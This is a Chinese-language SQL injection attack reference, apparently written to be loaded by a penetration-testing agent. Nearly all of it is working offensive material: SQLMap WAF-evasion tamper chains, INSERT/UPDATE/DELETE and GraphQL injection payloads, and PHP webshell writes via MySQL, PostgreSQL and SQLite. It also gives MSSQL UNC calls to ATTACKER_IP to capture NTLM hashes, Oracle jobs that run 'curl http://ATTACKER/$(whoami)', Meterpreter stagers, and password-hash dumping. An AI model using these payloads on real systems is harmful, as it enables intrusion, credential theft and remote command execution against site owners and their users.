# SQLMap 进阶工作流与深入 SQL 注入技术

> **加载判据**：需 SQLMap tamper 链配方、INSERT/UPDATE/DELETE 注入模式、GraphQL+SQLi、WAF 绕过 tamper 叠加，或数据库专项高级函数时加载本文档。

## 1. SQLMAP — 进阶工作流

### 1.1 Tamper 脚本矩阵
Tamper 改写载荷规避 WAF/IDS，逗号叠加。格式：`tamper | 效果 | 目标`。
```
space2comment | SELECT/**/username | 拦截字面空格
space2plus | SELECT+username | URL 编码空格过滤
space2hash | SELECT%23%0ausername | MySQL #\n 充当空格
space2mssqlblank | 随机空白(%00–%0F)替换空格 | MSSQL
space2morehash | 更激进 #\n 填充 | 严格 WAF 后 MySQL
between | NOT BETWEEN 0 AND 代替 > | 拦截比较运算符
charencode | 所有字符 URL 编码 | 通用规避
chardoubleencode | 双重 URL 编码 | WAF 前解码一次的代理
randomcase | SeLeCt | 大小写敏感 WAF
randomcomments | SEL/**/ECT | 基于签名 WAF
equaltolike | = → LIKE | 拦截 = 的 WAF
greatest | > → GREATEST(val,X)=val | 拦截运算符
ifnull2ifisnull | IFNULL → IF(ISNULL(...)) | MySQL 专用 WAF
modsecurityversioned | /*!50000SELECT*/ | MySQL ModSecurity CRS
modsecurityzeroversioned | /*!00000SELECT*/ | 版本匹配宽松的 ModSecurity
unionalltounion | UNION ALL SELECT → UNION SELECT | 针对 UNION ALL 规则
percentage | 字符间插 %：S%E%L%E%C%T | IIS/ASP classic
appendnullbyte | 追加 %00 | 语言层空字节截断
halfversionedmorekeywords | /*!0SELECT*/ | MySQL 版本注释
base64encode | 整个载荷 base64 | 自定义解码器
symboliclogical | AND→&&, OR→|| | 基于关键字 WAF
versionedkeywords | /*!SELECT*/ | MySQL 版本注释
versionedmorekeywords | 更多关键字 /*!*/ 包裹 | MySQL 扩展
bluecoat | SQL 关键字后空格替换 %09 | Blue Coat ProxySG
sp_password | 末尾追加 --sp_password | MSSQL 日志隐藏
```

### 1.2 WAF 绕过 Tamper 链配方
```bash
# ModSecurity CRS/MySQL
sqlmap -u "$URL" --tamper=space2comment,between,randomcase,modsecurityversioned
# Cloudflare/MySQL
sqlmap -u "$URL" --tamper=space2comment,charencode,randomcase,between
# IIS+通用 WAF/MSSQL
sqlmap -u "$URL" --tamper=space2mssqlblank,randomcase,charencode,sp_password
# 企业 WAF/Oracle
sqlmap -u "$URL" --tamper=between,randomcase,charencode
# 双层代理（前置只解码一次）
sqlmap -u "$URL" --tamper=chardoubleencode,space2comment,randomcase
# IIS/ASP 百分号过滤
sqlmap -u "$URL" --tamper=percentage,space2comment,randomcase
# 严格关键字 WAF/PostgreSQL
sqlmap -u "$URL" --tamper=space2comment,between,randomcase,symboliclogical
```

### 1.3 --technique 参数
`B` 布尔盲注；`E` 报错注入；`U` UNION（最快）；`S` 堆叠（MSSQL/PG）；`T` 时间盲注（最后手段）；`Q` 内联查询。
```bash
sqlmap -u "$URL" --technique=UE   # 只 UNION+报错（快、噪音小）
sqlmap -u "$URL" --technique=S --os-shell   # MSSQL xp_cmdshell 堆叠
sqlmap -u "$URL" --technique=BT   # 仅盲注（隐蔽侦察）
```

### 1.4 --risk 与 --level 组合
Level 1–5：1 GET/POST；2 加 Cookie；3 加 UA/Referer；4 每参数更多载荷；5 全部。
Risk 1–3：1 无害；2 重型时间盲注；3 OR 载荷（可能篡改数据，UPDATE/DELETE 风险）。
```bash
sqlmap -u "$URL" --level=5 --risk=3   # 全面扫描
sqlmap -u "$URL" --level=2 --risk=1   # 隐蔽初始侦察
sqlmap -u "$URL" --level=2 --cookie="token=abc*" --risk=2   # 聚焦 Cookie
```

### 1.5 二阶注入（--second-url）
```bash
sqlmap -u "https://target.com/register" \
  --data="username=test*&password=pass" \
  --second-url="https://target.com/profile" \
  --second-req="second_request.txt"
# --second-url：载荷生效 URL；--second-req：第二 URL 请求文件（可选）
```

### 1.6 OS 层利用
```bash
sqlmap -u "$URL" --os-shell   # 交互 OS shell（需堆叠+权限）；xp_cmdshell/UDF/PL-Python
sqlmap -u "$URL" --os-pwn     # Meterpreter；上传 stager 连 Metasploit
sqlmap -u "$URL" --file-read="/etc/passwd"
sqlmap -u "$URL" --file-write="shell.php" --file-dest="/var/www/html/shell.php"
sqlmap -u "$URL" --os-shell --dbms=mysql   # 指定 DBMS 确定 UDF 路径
```

### 1.7 常用参数参考
```
--dbms=mysql|mssql|oracle|pgsql|sqlite  强制 DBMS
--proxy="http://127.0.0.1:8080"  Burp 代理
--data="id=1*"  * 标记注入点
sqlmap -u "$URL" --data='{"id":"1*"}' --content-type="application/json"  JSON 体
--identify-waf  WAF 识别
--skip-urlencode  跳过 URL 编码
--prefix="')" --suffix="-- -"  自定义前后缀
-v 3  详细日志
--charset="0123456789abcdef"  指定字符集加速爆破
--threads=8  多线程盲注
--flush-session  清空会话缓存
```

## 2. INSERT / UPDATE / DELETE 注入模式

### 2.1 INSERT 语句注入
```sql
INSERT INTO logs (user, action) VALUES ('INPUT', 'login');
-- 注入：test','login'); SELECT SLEEP(5);--
INSERT INTO logs (user, action) VALUES ('test','login'); SELECT SLEEP(5);--', 'login');
-- MySQL 取数据（能看到插入行）：
INPUT: test',(SELECT password FROM users LIMIT 1))-- -
INSERT INTO logs (user, action) VALUES ('test',(SELECT password FROM users LIMIT 1))-- -', 'login');
-- Oracle：子查询必须带 FROM dual
INPUT: test'||(SELECT username FROM all_users WHERE ROWNUM=1)||'
-- 盲注式（看不到行）：基于时间把 IF 注入某列
INPUT: test' AND IF((SELECT SUBSTRING(password,1,1) FROM users LIMIT 1)='a', SLEEP(5), 0) AND '1'='1
```

### 2.2 UPDATE 语句注入
```sql
UPDATE users SET email='INPUT' WHERE id=1;
-- 覆写另一列：attacker@evil.com', is_admin='1
UPDATE users SET email='attacker@evil.com', is_admin='1' WHERE id=1;
-- 覆写 WHERE（扩大到所有行）：anything' WHERE 1=1;--
UPDATE users SET email='anything' WHERE 1=1;--' WHERE id=1;
-- 子查询取数据到可读列（PostgreSQL）：
INPUT: '||(SELECT password FROM users WHERE username='admin')||'
UPDATE profile SET bio=''||(SELECT password FROM users WHERE username='admin')||'' WHERE id=1;
```

### 2.3 DELETE 语句注入
```sql
DELETE FROM sessions WHERE token='INPUT';
-- 非破坏性验证（时间盲注，不删行）：
INPUT: ' OR IF((SELECT SUBSTRING(password,1,1) FROM users LIMIT 1)='a', SLEEP(5), 0) OR '
-- 布尔型（' OR '1'='1）会扩大 WHERE 到所有行，具破坏性，绝不对真实数据执行
```

### 2.4 针对 INSERT/UPDATE/DELETE 使用 SQLMap
```bash
sqlmap -u "$URL" --data="email=test@test.com" --technique=BST --risk=3 --level=3
# 需 --risk=3 启用 OR 载荷；用 --string/--not-string 标识响应
```

## 3. GRAPHQL 与 SQL 注入

### 3.1 批量查询注入
单 HTTP 请求中批量查询，每条可能命中不同 resolver/SQL 后端：
```json
[{"query": "{ user(id: \"1 OR 1=1--\") { name email } }"}, {"query": "{ product(id: \"1 UNION SELECT username,password FROM users--\") { title } }"}]
```

### 3.2 嵌套字段注入
```graphql
{ users(where: {name: "admin' OR '1'='1"}) { id email posts(orderBy: "created_at;SELECT SLEEP(5)--") { title } } }
```
参数级注入点：
```graphql
{ users(filter: {email_contains: "' OR 1=1--"}) { id } }
{ users(orderBy: "name ASC; WAITFOR DELAY '0:0:5'--") { id } }
{ users(limit: "1 UNION SELECT username,password FROM admins--") { id } }
{ search(query: "test' AND 1=CONVERT(int,(SELECT TOP 1 password FROM users))--") { id } }
```

### 3.3 Mutation 注入
```graphql
mutation { createUser(input: { name: "test',(SELECT password FROM users LIMIT 1))-- -" email: "a@b.com" }) { id } }
```

### 3.4 Introspection + SQLi 侦察
```graphql
{ __schema { types { name fields { name args { name type { name } } } } } }
```
重点关注 `id`、`filter`、`where`、`search`、`orderBy`、`sort`、`limit`、`offset` —— 通常直接映射 SQL 子句。

### 3.5 结合 GraphQL 使用 SQLMap
```bash
sqlmap -u "https://target.com/graphql" \
  --data='{"query":"{ user(id: \"1*\") { name } }"}' \
  --content-type="application/json" --technique=BEUST --tamper=space2comment
sqlmap -r graphql_request.txt -p "id" --dbms=postgresql   # 复杂查询用请求文件
```

## 4. 各数据库专项高级函数

### 4.1 PostgreSQL — 美元符号引用
```sql
SELECT 'admin'; SELECT $$admin$$; SELECT $tag$admin$tag$;
' UNION SELECT $$test$$,version()--
SELECT $$ALTER USER postgres PASSWORD 'newpass'$$::text;
-- COPY 文件读写
CREATE TEMP TABLE tmp(content text); COPY tmp FROM $$/etc/passwd$$; SELECT * FROM tmp;
COPY (SELECT $$<?php system($_GET['c']); ?>$$) TO $$/var/www/html/shell.php$$;
-- 大对象二进制 I/O
SELECT lo_import($$/etc/passwd$$, 1337); SELECT lo_get(1337);
-- PL/pgSQL 命令执行（需 CREATE LANGUAGE）
CREATE OR REPLACE FUNCTION cmd(text) RETURNS text AS $$ BEGIN RETURN (SELECT cmd_output FROM sys_exec($1)); END; $$ LANGUAGE plpgsql;
```

### 4.2 MSSQL — 链接服务器
```sql
SELECT * FROM master..sysservers; EXEC sp_linkedservers;
SELECT * FROM OPENQUERY(LINKED_SRV, 'SELECT @@version');
EXEC ('xp_cmdshell ''whoami''') AT [LINKED_SRV];
EXEC ('EXEC (''xp_cmdshell ''''whoami'''''') AT [LINKED_SRV_2]') AT [LINKED_SRV_1];
-- 凭据获取（UNC 捕获 NTLM 哈希，攻击机运行 Responder/Inveigh）
EXEC master..xp_dirtree '\\ATTACKER_IP\share'; EXEC master..xp_subdirs '\\ATTACKER_IP\share';
-- CLR 程序集（需 sysadmin/ALTER ASSEMBLY）
CREATE ASSEMBLY malicious FROM 0x4D5A... WITH PERMISSION_SET = UNSAFE;
CREATE PROCEDURE [dbo].[cmd_exec] @cmd NVARCHAR(4000) AS EXTERNAL NAME [malicious].[StoredProcedures].[cmd_exec]; EXEC cmd_exec 'whoami';
-- Agent 作业
USE msdb; EXEC dbo.sp_add_job @job_name = 'pwn';
EXEC sp_add_jobstep @job_name='pwn', @step_name='run', @subsystem='CmdExec', @command='whoami > C:\out.txt';
EXEC sp_add_jobserver @job_name='pwn'; EXEC sp_start_job @job_name='pwn';
```

### 4.3 Oracle — DBMS_PIPE 与高级包
```sql
' AND 1=DBMS_PIPE.RECEIVE_MESSAGE('a', 5)--   -- 时间盲注，无 SLEEP 环境
' AND 1=DBMS_LOCK.SLEEP(5)--
' AND 1=(SELECT COUNT(*) FROM all_objects a, all_objects b)--
-- DBMS_SCHEDULER OS 命令
BEGIN DBMS_SCHEDULER.CREATE_JOB(job_name=>'pwn', job_type=>'EXECUTABLE', job_action=>'/bin/bash', number_of_arguments=>2, enabled=>FALSE);
DBMS_SCHEDULER.SET_JOB_ARGUMENT_VALUE('pwn', 1, '-c');
DBMS_SCHEDULER.SET_JOB_ARGUMENT_VALUE('pwn', 2, 'curl http://ATTACKER/$(whoami)'); DBMS_SCHEDULER.ENABLE('pwn'); END;
-- XMLTYPE XXE 带外
SELECT XMLTYPE('<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://ATTACKER/'||(SELECT user FROM dual)||'">]><foo>&xxe;</foo>') FROM dual;
-- DBMS_JAVA 执行 OS 命令
SELECT DBMS_JAVA.RUNJAVA('oracle/aurora/util/Wrapper /bin/bash -c "curl http://ATTACKER/$(id)"') FROM dual;
```

### 4.4 MySQL — 高级技巧
```sql
HANDLER users OPEN; HANDLER users READ FIRST; HANDLER users CLOSE;  -- 绕过 SELECT 关键字
SET @q=0x53454C454354202A2046524F4D207573657273; -- SELECT * FROM users
PREPARE stmt FROM @q;
EXECUTE stmt;
SELECT database_name, table_name FROM mysql.innodb_table_stats;  -- 绕过 information_schema
SELECT table_name FROM sys.schema_table_statistics WHERE table_schema=database();
SELECT table_name FROM sys.x$schema_table_statistics;
SELECT 0x3C3F706870... INTO DUMPFILE '/var/www/html/shell.php';  -- 二进制安全单行写入
```

### 4.5 SQLite — 高级技术
```sql
ATTACH DATABASE '/var/www/html/shell.php' AS pwn;
CREATE TABLE pwn.cmd (txt text);
INSERT INTO pwn.cmd VALUES ('<?php system($_GET["c"]); ?>');
SELECT load_extension('/path/to/malicious.so');  -- 需 SQLITE_ENABLE_LOAD_EXTENSION
SELECT * FROM users WHERE password GLOB 'a*';   -- GLOB 盲注（LIKE 替代）
```

## 5. WAF 绕过 — 进阶 TAMPER 链模式

### 5.1 ModSecurity CRS v3
```sql
/*!50000SELECT*/ /*!50000username*/ /*!50000FROM*/ /*!50000users*/   -- 偏执级 1
%53%45%4C%45%43%54/**/username/**/FROM/**/users   -- 偏执级 2
-- sqlmap --tamper=modsecurityversioned,space2comment,randomcase,between
```

### 5.2 Cloudflare
```sql
/*!50000UniOn*/ /*!50000SeLeCt*/ 1,2,3
%0aSELECT%0a*%0aFROM%0ausers
%09UNION%09SELECT%09*%09FROM%09users
```

### 5.3 AWS WAF
```sql
{"id": "1 AND 1=1"}   -- 基于 JSON 的 SQLi（Content-Type: application/json）
-- 分块传输编码可把载荷拆到多个分块，绕过 WAF 重组
```

### 5.4 多层编码
```sql
%2527 → %27 → '   -- 双重 URL 编码
ʼ (U+02BC) → ' ；＇(U+FF07) → '   -- Unicode 规范化
%53ELECT → SELECT   -- 部分编码
```

## 6. 速查表 — SQLMAP 命令组合
```bash
# 全自动 + WAF 规避 + 盲注 + OS shell
sqlmap -u "$URL" -p "id" --dbms=mysql --level=5 --risk=3 \
  --tamper=space2comment,between,randomcase --technique=BEUST --threads=8 --os-shell
# POST JSON API 带自定义头
sqlmap -u "$URL" --data='{"user_id":"1*"}' --content-type="application/json" \
  -H "Authorization: Bearer TOKEN" --tamper=charencode --technique=BT
# 基于 Cookie 的注入
sqlmap -u "$URL" --cookie="id=1*" --level=2 --risk=2
# 二阶注入
sqlmap -r register.txt --second-url="https://target.com/profile"
# 读取密码哈希
sqlmap -u "$URL" -p "id" --passwords --threads=8
# 转储指定表
sqlmap -u "$URL" -D dbname -T users -C username,password --dump
# 枚举权限
sqlmap -u "$URL" --privileges --roles
```
